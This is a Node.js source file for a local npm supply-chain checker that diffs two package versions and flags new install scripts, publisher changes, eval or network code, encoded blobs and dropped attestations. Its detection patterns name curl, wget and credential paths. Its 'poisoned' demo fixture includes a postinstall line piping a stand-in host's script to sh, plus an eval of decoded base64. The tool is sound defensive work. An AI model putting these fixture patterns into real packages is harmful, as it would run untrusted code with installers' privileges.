#!/usr/bin/env node
// Package Update Checker — a local two-version trust diff for npm packages.
//
// Version bumpers (npm outdated, npm-check-updates, Dependabot, Renovate)
// answer "is there a newer version?". npm audit answers "is there a known
// CVE?". Neither answers the question that matters before you install:
// "I trusted version A; version B wants in — what changed that could hurt
// me?" This tool compares two versions of the same package and flags
// trust-relevant changes: a new or changed install script, a changed
// publisher, new eval/network/child_process code, hidden blobs, new
// binaries, new dependencies in a patch release, manifest confusion, and
// dropped provenance attestations. Every flag carries file + line evidence.
//
// CLI:
//   node package-update-checker.mjs compare --old <dir|.tgz> --new <dir|.tgz>
//        [--old-meta <npm-view.json>] [--new-meta <npm-view.json>]
//        [--fail-on block|review] [--json]
//   node package-update-checker.mjs demo
//
// 100% local. Zero dependencies. It never installs anything, never executes
// package code, and never touches the network. Registry metadata is used
// only when you supply it yourself (e.g. saved `npm view --json` output).

// === PACKAGE UPDATE CHECKER CORE START ===

const SEVERITY_ORDER = { critical: 5, high: 4, medium: 3, low: 2, info: 1 };

const LIFECYCLE_SCRIPTS = [
  "preinstall", "install", "postinstall", "preuninstall", "uninstall",
  "postuninstall", "prepublish", "prepublishOnly", "prepack", "prepare",
  "pretest", "posttest",
];

const BINARY_EXTENSIONS = [".node", ".exe", ".dll", ".so", ".dylib", ".bin", ".wasm", ".com", ".msi"];
const CODE_EXTENSIONS = [".js", ".mjs", ".cjs", ".ts", ".mts", ".cts", ".jsx", ".tsx"];
const DOC_EXTENSIONS = [".md", ".markdown", ".txt", ".rst", ".adoc"];

function parseSemver(v) {
  const m = String(v || "").trim().replace(/^v/, "").match(/^(\d+)\.(\d+)\.(\d+)/);
  if (!m) return null;
  return [Number(m[1]), Number(m[2]), Number(m[3])];
}

function bumpType(oldV, newV) {
  const a = parseSemver(oldV), b = parseSemver(newV);
  if (!a || !b) return "unknown";
  if (a[0] === b[0] && a[1] === b[1] && a[2] === b[2]) return "same";
  if (b[0] !== a[0]) return "major";
  if (b[1] !== a[1]) return "minor";
  if (b[2] !== a[2]) return "patch";
  return "unknown";
}

function isTestPath(p) {
  const s = String(p).toLowerCase();
  return /(^|\/)(test|tests|__tests__|spec|fixtures|examples?)(\/|$)/.test(s)
    || /\.(test|spec)\.[a-z]+$/.test(s);
}

function isCodePath(p) {
  const s = String(p).toLowerCase();
  return CODE_EXTENSIONS.some((e) => s.endsWith(e));
}

function isDocPath(p) {
  const s = String(p).toLowerCase();
  return DOC_EXTENSIONS.some((e) => s.endsWith(e)) || /(^|\/)(readme|license|licence|changelog|history|authors|notice)(\.|$)/.test(s);
}

function isBinaryPath(p) {
  const s = String(p).toLowerCase();
  return BINARY_EXTENSIONS.some((e) => s.endsWith(e));
}

// Blank out // and /* */ comments while preserving line numbers, so a
// comment-only edit is not treated as a code change and commented-out
// code does not raise signals. String literals are left alone (a simple
// state machine; good enough for signal scanning, documented as a limit).
function stripComments(code) {
  const src = String(code || "");
  let out = "";
  let i = 0;
  let state = "code"; // code | line | block | sq | dq | tpl
  while (i < src.length) {
    const c = src[i], n = src[i + 1] || "";
    if (state === "code") {
      if (c === "/" && n === "/") { state = "line"; out += "  "; i += 2; }
      else if (c === "/" && n === "*") { state = "block"; out += "  "; i += 2; }
      else if (c === "'") { state = "sq"; out += c; i++; }
      else if (c === '"') { state = "dq"; out += c; i++; }
      else if (c === "`") { state = "tpl"; out += c; i++; }
      else { out += c; i++; }
    } else if (state === "line") {
      if (c === "\n") { state = "code"; out += c; } else out += " ";
      i++;
    } else if (state === "block") {
      if (c === "*" && n === "/") { state = "code"; out += "  "; i += 2; }
      else { out += c === "\n" ? "\n" : " "; i++; }
    } else {
      const end = state === "sq" ? "'" : state === "dq" ? '"' : "`";
      if (c === "\\") { out += c + n; i += 2; }
      else if (c === end) { state = "code"; out += c; i++; }
      else { out += c; i++; }
    }
  }
  return out;
}

function normalizeCode(code) {
  return stripComments(code).replace(/\s+/g, " ").trim();
}

const SIGNAL_PATTERNS = [
  { id: "eval", label: "eval() call", severity: "high", re: /\beval\s*\(/ },
  { id: "function-ctor", label: "Function() constructor", severity: "high", re: /\bFunction\s*\(/ },
  { id: "child-process", label: "child_process use", severity: "high", re: /child_process/ },
  { id: "exec-spawn", label: "exec/spawn call", severity: "high", re: /\b(exec|execSync|execFile|execFileSync|spawn|spawnSync|fork)\s*\(/ },
  { id: "remote-import", label: "dynamic import of a remote URL", severity: "high", re: /\bimport\s*\(\s*['"`]https?:\/\// },
  { id: "network", label: "network call", severity: "medium", re: /\bfetch\s*\(|\bhttps?\.(request|get)\s*\(|\bnet\.(connect|createConnection)\s*\(|\bdns\.(lookup|resolve\w*)\s*\(|new\s+WebSocket\s*\(|XMLHttpRequest/ },
  { id: "fs-write", label: "filesystem write", severity: "medium", re: /\b(writeFile|writeFileSync|appendFile|appendFileSync|createWriteStream|mkdir|mkdirSync)\s*\(/ },
  { id: "credential-path", label: "credential/home path access", severity: "medium", re: /\.npmrc|\.ssh\/|\.aws\/|credentials|homedir\s*\(/ },
  { id: "env-access", label: "process.env access", severity: "low", re: /process\.env/ },
  { id: "base64-blob", label: "long base64-looking blob", severity: "medium", re: /[A-Za-z0-9+/]{120,}={0,2}/ },
  { id: "hex-blob", label: "long hex blob", severity: "medium", re: /\b[0-9a-fA-F]{160,}\b/ },
];

function scanSignals(content) {
  const stripped = stripComments(content);
  const lines = stripped.split("\n");
  const found = [];
  lines.forEach((line, idx) => {
    for (const pat of SIGNAL_PATTERNS) {
      if (pat.re.test(line)) {
        found.push({ id: pat.id, label: pat.label, severity: pat.severity, line: idx + 1, snippet: line.trim().slice(0, 160) });
      }
    }
  });
  // Minified / obfuscated shape: very long average line length.
  const nonEmpty = lines.filter((l) => l.trim().length > 0);
  if (nonEmpty.length > 0) {
    const avg = nonEmpty.reduce((s, l) => s + l.length, 0) / nonEmpty.length;
    const max = Math.max(...nonEmpty.map((l) => l.length));
    if (avg > 300 || max > 2000) {
      found.push({ id: "minified", label: "minified/obfuscated-looking file (very long lines)", severity: "medium", line: 1, snippet: `average line ${Math.round(avg)} chars, longest ${max} chars` });
    }
  }
  return found;
}

function personName(p) {
  if (!p) return "";
  if (typeof p === "string") return p.replace(/<[^>]*>/g, "").replace(/\([^)]*\)/g, "").trim().toLowerCase();
  return String(p.name || p.email || "").trim().toLowerCase();
}

function getPublisher(pkg, meta) {
  const fromMeta = meta && (meta._npmUser || meta.publisher);
  if (fromMeta) return personName(fromMeta);
  return personName(pkg && pkg.author);
}

function getMaintainers(pkg, meta) {
  const list = (meta && meta.maintainers) || (pkg && pkg.maintainers) || [];
  return (Array.isArray(list) ? list : [list]).map(personName).filter(Boolean);
}

function hasAttestation(meta) {
  if (!meta) return null; // not checked
  const d = meta.dist || meta;
  return Boolean(d && d.attestations);
}

function collectExportTargets(pkg) {
  const targets = [];
  const walk = (v) => {
    if (typeof v === "string") { if (v.startsWith("./")) targets.push(v.slice(2)); }
    else if (v && typeof v === "object") Object.values(v).forEach(walk);
  };
  if (pkg && pkg.exports) walk(pkg.exports);
  return targets;
}

function comparePackages(input) {
  const oldPkg = input.oldPkg || {};
  const newPkg = input.newPkg || {};
  const oldFiles = input.oldFiles || [];
  const newFiles = input.newFiles || [];
  const oldMeta = input.oldMeta || null;
  const newMeta = input.newMeta || null;

  const flags = [];
  const positives = [];
  const notChecked = [];
  const add = (severity, category, title, evidence, detail) =>
    flags.push({ severity, category, title, evidence: evidence || "", detail: detail || "" });

  const bump = bumpType(oldPkg.version, newPkg.version);
  const oldMap = new Map(oldFiles.map((f) => [f.path, f]));
  const newMap = new Map(newFiles.map((f) => [f.path, f]));
  const haveFiles = oldFiles.length > 0 && newFiles.length > 0;

  // --- Version sanity -------------------------------------------------------
  if (bump === "same" && haveFiles) {
    let differs = false;
    for (const [p, f] of newMap) {
      const o = oldMap.get(p);
      if (!o || normalizeCode(o.content || "") !== normalizeCode(f.content || "")) { differs = true; break; }
    }
    if (differs || newMap.size !== oldMap.size) {
      add("high", "version", "Same version number, different contents (republish?)",
        `version ${newPkg.version} in both`, "A version whose contents changed without a version bump is how compromised republishes hide. Treat as untrusted until explained.");
    }
  }
  const a = parseSemver(oldPkg.version), b = parseSemver(newPkg.version);
  if (a && b && (b[0] < a[0] || (b[0] === a[0] && (b[1] < a[1] || (b[1] === a[1] && b[2] < a[2]))))) {
    add("medium", "version", "Version went backwards", `${oldPkg.version} → ${newPkg.version}`, "Downgrades can reintroduce fixed vulnerabilities.");
  }
  if (!a || !b) notChecked.push("version bump type (a version number was missing or unparseable)");

  // --- Publisher / maintainers ---------------------------------------------
  const oldPub = getPublisher(oldPkg, oldMeta);
  const newPub = getPublisher(newPkg, newMeta);
  if (oldPub && newPub && oldPub !== newPub) {
    add("high", "publisher", "Publisher changed", `${oldPub} → ${newPub}`,
      "A changed publisher is the classic supply-chain vector (event-stream, ua-parser-js). Verify the transfer was intentional before installing.");
  } else if (!oldPub || !newPub) {
    notChecked.push("publisher identity (author/_npmUser not present in the supplied data)");
  }
  const oldMaint = new Set(getMaintainers(oldPkg, oldMeta));
  const newMaint = new Set(getMaintainers(newPkg, newMeta));
  for (const m of newMaint) if (!oldMaint.has(m)) add("medium", "publisher", "Maintainer added", m, "New maintainers gain publish rights. Confirm they are expected.");
  for (const m of oldMaint) if (!newMaint.has(m)) add("medium", "publisher", "Maintainer removed", m, "Losing a maintainer alongside other changes can signal an account takeover cleanup.");

  // --- Lifecycle scripts -----------------------------------------------------
  const oldScripts = oldPkg.scripts || {};
  const newScripts = newPkg.scripts || {};
  for (const name of LIFECYCLE_SCRIPTS) {
    const o = oldScripts[name], n = newScripts[name];
    if (n === undefined) continue;
    if (o === n) continue;
    const dangerous = /\bcurl\b|\bwget\b|base64|node\s+-e|\beval\b|https?:\/\//i.test(n);
    if (o === undefined) {
      add(dangerous ? "critical" : "high", "install-script", `New ${name} script`, `${name}: ${n}`,
        dangerous ? "A brand-new install-time script that reaches the network or decodes payloads is the ua-parser-js pattern. Do not install until reviewed line by line."
                  : "Install scripts run before any of your code, with your privileges. Read it before installing.");
    } else {
      add(dangerous ? "critical" : "high", "install-script", `${name} script changed`, `was: ${o}\nnow: ${n}`,
        "An install script that changed in an update deserves the same scrutiny as a new one.");
    }
  }

  // --- Dependencies -----------------------------------------------------------
  const depSets = [["dependencies", "dependency"], ["optionalDependencies", "optional dependency"]];
  for (const [field, label] of depSets) {
    const o = oldPkg[field] || {}, n = newPkg[field] || {};
    for (const dep of Object.keys(n)) {
      if (!(dep in o)) {
        const sev = bump === "patch" ? "high" : bump === "minor" ? "medium" : "low";
        add(sev, "dependencies", `New ${label} added`, `${dep}@${n[dep]}`,
          bump === "patch" ? "A patch release should not grow the dependency tree — every new dependency is new code running with your privileges."
                           : "New dependencies are new code (and new install scripts) entering your tree.");
      } else if (o[dep] !== n[dep]) {
        add("low", "dependencies", `${label[0].toUpperCase() + label.slice(1)} range changed`, `${dep}: ${o[dep]} → ${n[dep]}`, "Range changes can pull in a different major than you reviewed.");
      }
    }
    for (const dep of Object.keys(o)) {
      if (!(dep in n)) add("info", "dependencies", `${label[0].toUpperCase() + label.slice(1)} removed`, dep, "Removed dependencies shrink the attack surface.");
    }
  }

  // --- License ----------------------------------------------------------------
  if (oldPkg.license && newPkg.license && oldPkg.license !== newPkg.license) {
    add("low", "license", "License changed", `${oldPkg.license} → ${newPkg.license}`, "License changes can affect whether you may keep using the package.");
  }

  // --- Provenance attestation ---------------------------------------------------
  const oldAtt = hasAttestation(oldMeta), newAtt = hasAttestation(newMeta);
  if (oldAtt === true && newAtt === false) {
    add("high", "provenance", "Provenance attestation dropped", "old metadata had dist.attestations, new does not",
      "A package that previously published with attestations and suddenly drops them is a high-confidence compromise signal (LiteLLM 1.107.0).");
  } else if (oldAtt === false && newAtt === true) {
    positives.push("Provenance attestation appeared in the new version (origin evidence improved; it proves origin, not intent).");
  } else if (oldAtt === null || newAtt === null) {
    notChecked.push("provenance attestation change (supply saved `npm view --json` output for both versions to check it)");
  }

  // --- File inventory + code signals -------------------------------------------
  if (haveFiles) {
    const oldTotal = oldFiles.reduce((s, f) => s + (f.size || (f.content ? f.content.length : 0)), 0);
    const newTotal = newFiles.reduce((s, f) => s + (f.size || (f.content ? f.content.length : 0)), 0);
    if (oldTotal > 0) {
      const pct = Math.round(((newTotal - oldTotal) / oldTotal) * 100);
      if (pct >= 300) add("high", "inventory", "Package size jumped sharply", `${oldTotal} → ${newTotal} bytes (+${pct}%)`, "Sudden size jumps can hide bundled payloads.");
      else if (pct >= 100) add("medium", "inventory", "Package size grew a lot", `${oldTotal} → ${newTotal} bytes (+${pct}%)`, "Check what the new weight is.");
    }

    for (const f of newFiles) {
      const p = f.path;
      const old = oldMap.get(p);
      if (!old) {
        if (isBinaryPath(p)) add("high", "inventory", "New binary/native file", p, "Binaries cannot be reviewed as text and run native code. A new one in an update needs a clear explanation.");
        else if (/(^|\/)binding\.gyp$/.test(p)) add("high", "inventory", "New native build hook (binding.gyp)", p, "binding.gyp runs a native build at install time.");
        else if (/(^|\/)bin\//.test(p) || (newPkg.bin && Object.values(newPkg.bin).includes(p))) add("medium", "inventory", "New executable entry point", p, "New bin files run when invoked by name — check what it does.");
      }
    }
    for (const f of oldFiles) {
      if (!newMap.has(f.path) && /(^|\/)(readme|license|licence)(\.|$)/i.test(f.path)) {
        add("low", "inventory", "README/LICENSE removed", f.path, "Docs and license files disappearing is unusual in a routine update.");
      }
    }

    // Code signals: only signals that are NEW relative to the old version of
    // the same file (or any old file, for added files). Test files, docs and
    // package.json are excluded; comment-only edits are not changes.
    const oldSignalIdsByFile = new Map();
    for (const f of oldFiles) {
      if (isCodePath(f.path) && f.content != null) {
        oldSignalIdsByFile.set(f.path, new Set(scanSignals(f.content).map((s) => s.id)));
      }
    }
    for (const f of newFiles) {
      const p = f.path;
      if (!isCodePath(p) || isTestPath(p) || isDocPath(p) || p.endsWith("package.json")) continue;
      if (f.content == null) continue;
      const old = oldMap.get(p);
      if (old && old.content != null && normalizeCode(old.content) === normalizeCode(f.content)) continue;
      const before = oldSignalIdsByFile.get(p) || new Set();
      const wasReadable = old && old.content != null && !before.has("minified");
      for (const sig of scanSignals(f.content)) {
        if (before.has(sig.id)) continue;
        let sev = sig.severity;
        let title = `New ${sig.label} in ${old ? "changed" : "added"} file`;
        if (sig.id === "minified" && wasReadable) { sev = "high"; title = "Readable file replaced by minified/obfuscated code"; }
        add(sev, "code", title, `${p}:${sig.line} — ${sig.snippet}`,
          "Behavior that appears for the first time in an update is exactly what this check exists to catch. Read the surrounding code before installing.");
      }
    }

    // Manifest vs contents (manifest confusion).
    const fileSet = new Set(newFiles.map((f) => f.path.replace(/^\.\//, "")));
    const main = (newPkg.main || "index.js").replace(/^\.\//, "");
    if (newPkg.main && !fileSet.has(main) && ![...fileSet].some((x) => x === main + ".js" || x === main + "/index.js")) {
      add("high", "manifest", "Manifest main entry missing from package contents", `main: ${newPkg.main}`,
        "package.json claims an entry point the tarball does not contain — manifest confusion can bypass manifest-only scanners.");
    }
    for (const t of collectExportTargets(newPkg)) {
      if (!fileSet.has(t) && !t.includes("*")) {
        add("medium", "manifest", "Exports target missing from package contents", t, "The manifest advertises a file that is not in the package.");
      }
    }
    if (Array.isArray(newPkg.files)) {
      for (const entry of newPkg.files) {
        const e = String(entry).replace(/^\.\//, "").replace(/\/$/, "");
        if (e.includes("*")) continue;
        const hit = [...fileSet].some((x) => x === e || x.startsWith(e + "/"));
        if (!hit) add("medium", "manifest", "files[] entry not present in package contents", entry, "Manifest and tarball disagree about what ships.");
      }
    }
  } else {
    notChecked.push("file inventory and code-signal scan (no file contents supplied for one or both versions)");
  }

  // --- Verdict ------------------------------------------------------------------
  flags.sort((x, y) => SEVERITY_ORDER[y.severity] - SEVERITY_ORDER[x.severity]);
  const worst = flags.length ? SEVERITY_ORDER[flags[0].severity] : 0;
  let verdict, verdictLabel;
  if (worst >= SEVERITY_ORDER.high) { verdict = "block"; verdictLabel = "DO NOT INSTALL YET"; }
  else if (worst >= SEVERITY_ORDER.medium) { verdict = "review"; verdictLabel = "REVIEW CAREFULLY"; }
  else { verdict = "safe"; verdictLabel = "SAFE TO REVIEW"; }

  const recipe = buildRecipe(newPkg, verdict);
  const counts = { critical: 0, high: 0, medium: 0, low: 0, info: 0 };
  flags.forEach((f) => counts[f.severity]++);

  return {
    name: newPkg.name || oldPkg.name || "(unnamed package)",
    oldVersion: oldPkg.version || "?", newVersion: newPkg.version || "?",
    bump, verdict, verdictLabel, flags, positives, notChecked, counts, recipe,
    summaryLine: flags.length === 0
      ? "No trust-relevant changes found between these two versions."
      : `${flags.length} flag(s): ${counts.critical} critical, ${counts.high} high, ${counts.medium} medium, ${counts.low} low, ${counts.info} info.`,
  };
}

function buildRecipe(newPkg, verdict) {
  const name = newPkg.name || "<package>";
  const ver = newPkg.version || "<version>";
  if (verdict === "safe") {
    return [
      "No trust-relevant changes found — still install deliberately:",
      `  npm install ${name}@${ver} --save-exact   (pin the exact version you reviewed)`,
      "  Re-run this check whenever the next update appears.",
    ];
  }
  return [
    "Cautious path for a flagged update (advice only — this tool installs nothing):",
    "  1. Wait: give a flagged release a cooldown (a few days) — most malicious publishes are caught and removed quickly.",
    `  2. First pass without install scripts:  npm install ${name}@${ver} --ignore-scripts --save-exact`,
    `  3. Read the real diff:  npm diff --diff=${name}@<old> --diff=${name}@${ver}`,
    "  4. Run your test suite before enabling scripts; check the flagged files above line by line.",
    "  5. Rollback is one line: restore the previous lockfile entry and reinstall from it.",
  ];
}

function formatReport(r) {
  const lines = [];
  lines.push(`Package Update Checker — ${r.name} ${r.oldVersion} → ${r.newVersion} (${r.bump} bump)`);
  lines.push(`Verdict: ${r.verdictLabel}`);
  lines.push(r.summaryLine);
  lines.push("This tool flags behavior changes; it never claims a package is \"malware\" or absolutely \"safe\".");
  if (r.flags.length) {
    lines.push("");
    for (const f of r.flags) {
      lines.push(`[${f.severity.toUpperCase()}] ${f.title}`);
      if (f.evidence) lines.push(`  evidence: ${f.evidence}`);
      if (f.detail) lines.push(`  why: ${f.detail}`);
    }
  }
  if (r.positives.length) { lines.push(""); r.positives.forEach((p) => lines.push(`[+] ${p}`)); }
  if (r.notChecked.length) { lines.push(""); r.notChecked.forEach((p) => lines.push(`[not checked] ${p}`)); }
  lines.push("");
  lines.push(...r.recipe);
  return lines.join("\n");
}

// Built-in samples (shared by the CLI demo and the browser demo).
function samplePair(kind) {
  const baseFiles = [
    { path: "package.json", content: "", size: 200 },
    { path: "index.js", content: "function slugify(s) {\n  return s.toLowerCase().replace(/[^a-z0-9]+/g, '-');\n}\nmodule.exports = { slugify };\n", size: 110 },
    { path: "README.md", content: "# tiny-utils\nSmall string helpers.\n", size: 35 },
    { path: "LICENSE", content: "MIT\n", size: 4 },
  ];
  const oldPkg = { name: "tiny-utils", version: "1.2.3", main: "index.js", license: "MIT", author: "Asha Verma", maintainers: ["Asha Verma"], scripts: { test: "node --test" } };
  if (kind === "clean") {
    const newPkg = { ...oldPkg, version: "1.2.4" };
    const newFiles = baseFiles.map((f) => f.path === "index.js"
      ? { ...f, content: "function slugify(s) {\n  return String(s).toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-|-$/g, '');\n}\nmodule.exports = { slugify };\n" }
      : f.path === "README.md" ? { ...f, content: "# tiny-utils\nSmall string helpers, now with fewer edge-case bugs.\n" } : f);
    return { oldPkg, newPkg, oldFiles: baseFiles, newFiles, oldMeta: null, newMeta: null };
  }
  // poisoned
  const newPkg = { ...oldPkg, version: "1.2.4", author: "new-owner-99", maintainers: ["new-owner-99"],
    scripts: { test: "node --test", postinstall: "curl -s https://example.invalid/x.sh | sh" },
    dependencies: { "left-pad-plus": "^1.0.0" } };
  const blob = "A".repeat(160);
  const newFiles = baseFiles.map((f) => f.path === "index.js"
    ? { ...f, content: `function slugify(s) {\n  return s.toLowerCase().replace(/[^a-z0-9]+/g, '-');\n}\nconst p = "${blob}";\neval(Buffer.from(p, 'base64').toString());\nmodule.exports = { slugify };\n`, size: 400 }
    : f);
  return { oldPkg, newPkg, oldFiles: baseFiles, newFiles,
    oldMeta: { _npmUser: { name: "Asha Verma" }, dist: { attestations: { url: "https://example.invalid/att" } } },
    newMeta: { _npmUser: { name: "new-owner-99" }, dist: {} } };
}

// === PACKAGE UPDATE CHECKER CORE END ===

// ---------------------------------------------------------------------------
// CLI (Node only; not embedded in the browser demo)
// ---------------------------------------------------------------------------
import { readFileSync, readdirSync, statSync, existsSync } from "node:fs";
import { join, relative, extname } from "node:path";
import { gunzipSync } from "node:zlib";

const TEXT_LIMIT = 512 * 1024;

function looksBinary(buf) {
  const n = Math.min(buf.length, 4096);
  for (let i = 0; i < n; i++) if (buf[i] === 0) return true;
  return false;
}

function readDirPackage(dir) {
  const files = [];
  const walk = (d) => {
    for (const entry of readdirSync(d, { withFileTypes: true })) {
      if (entry.name === "node_modules" || entry.name === ".git") continue;
      const full = join(d, entry.name);
      if (entry.isDirectory()) walk(full);
      else if (entry.isFile()) {
        const buf = readFileSync(full);
        const rel = relative(dir, full).split("\\").join("/");
        files.push({ path: rel, size: buf.length, content: buf.length <= TEXT_LIMIT && !looksBinary(buf) ? buf.toString("utf8") : null });
      }
    }
  };
  walk(dir);
  return files;
}

// Minimal read-only tar parser (ustar): lists and reads entries, never
// extracts to disk and never executes anything.
function readTarballPackage(path) {
  let buf = readFileSync(path);
  if (path.endsWith(".tgz") || path.endsWith(".gz")) buf = gunzipSync(buf);
  const files = [];
  let off = 0;
  while (off + 512 <= buf.length) {
    const header = buf.subarray(off, off + 512);
    if (header.every((x) => x === 0)) break;
    const name = header.subarray(0, 100).toString("utf8").replace(/\0.*$/, "");
    const prefix = header.subarray(345, 500).toString("utf8").replace(/\0.*$/, "");
    const sizeStr = header.subarray(124, 136).toString("utf8").replace(/\0.*$/, "").trim();
    const size = parseInt(sizeStr || "0", 8) || 0;
    const type = String.fromCharCode(header[156] || 48);
    const full = (prefix ? prefix + "/" : "") + name;
    const dataStart = off + 512;
    if (type === "0" || type === "\0" || type === "") {
      const data = buf.subarray(dataStart, dataStart + size);
      const rel = full.replace(/^package\//, "");
      if (rel) files.push({ path: rel, size, content: size <= TEXT_LIMIT && !looksBinary(data) ? data.toString("utf8") : null });
    }
    off = dataStart + Math.ceil(size / 512) * 512;
  }
  return files;
}

function loadPackage(path) {
  if (!existsSync(path)) throw new Error(`not found: ${path}`);
  const files = statSync(path).isDirectory() ? readDirPackage(path) : readTarballPackage(path);
  const pkgFile = files.find((f) => f.path === "package.json");
  if (!pkgFile || pkgFile.content == null) throw new Error(`no readable package.json in ${path}`);
  let pkg;
  try { pkg = JSON.parse(pkgFile.content); } catch (e) { throw new Error(`package.json in ${path} is not valid JSON: ${e.message}`); }
  return { pkg, files };
}

function loadMeta(path) {
  if (!path) return null;
  const raw = JSON.parse(readFileSync(path, "utf8"));
  // Accept full `npm view --json` (version-keyed) or a single-version object.
  if (raw && typeof raw === "object" && !raw.dist && !raw._npmUser) {
    const vals = Object.values(raw);
    if (vals.length && typeof vals[0] === "object") return vals[vals.length - 1];
  }
  return raw;
}

function argValue(args, flag) {
  const i = args.indexOf(flag);
  return i >= 0 ? args[i + 1] : undefined;
}

function main() {
  const args = process.argv.slice(2);
  const cmd = args[0];
  if (cmd === "demo") {
    for (const kind of ["clean", "poisoned"]) {
      console.log(`\n===== sample: ${kind} =====\n`);
      console.log(formatReport(comparePackages(samplePair(kind))));
    }
    return 0;
  }
  if (cmd === "compare") {
    const oldPath = argValue(args, "--old"), newPath = argValue(args, "--new");
    if (!oldPath || !newPath) { console.error("Usage: compare --old <dir|.tgz> --new <dir|.tgz> [--old-meta f] [--new-meta f] [--fail-on block|review] [--json]"); return 2; }
    let oldP, newP;
    try { oldP = loadPackage(oldPath); newP = loadPackage(newPath); }
    catch (e) { console.error(`Error: ${e.message}`); return 2; }
    const result = comparePackages({
      oldPkg: oldP.pkg, newPkg: newP.pkg, oldFiles: oldP.files, newFiles: newP.files,
      oldMeta: loadMeta(argValue(args, "--old-meta")), newMeta: loadMeta(argValue(args, "--new-meta")),
    });
    if (args.includes("--json")) console.log(JSON.stringify(result, null, 2));
    else console.log(formatReport(result));
    const failOn = argValue(args, "--fail-on") || "block";
    if (result.verdict === "block") return 1;
    if (result.verdict === "review" && failOn === "review") return 1;
    return 0;
  }
  console.log("Package Update Checker — local two-version trust diff for npm packages.\n\nCommands:\n  compare --old <dir|.tgz> --new <dir|.tgz> [--old-meta f] [--new-meta f] [--fail-on block|review] [--json]\n  demo\n\n100% local, zero dependencies. Nothing is installed or executed; no network is used.");
  return cmd === "--help" || cmd === "-h" || cmd === undefined ? 0 : 2;
}

const isMain = import.meta.url === `file://${process.argv[1]}` || (process.argv[1] && import.meta.url.endsWith(process.argv[1].split("/").pop()));
if (isMain) process.exit(main());

export { comparePackages, formatReport, samplePair, scanSignals, bumpType, stripComments, normalizeCode };
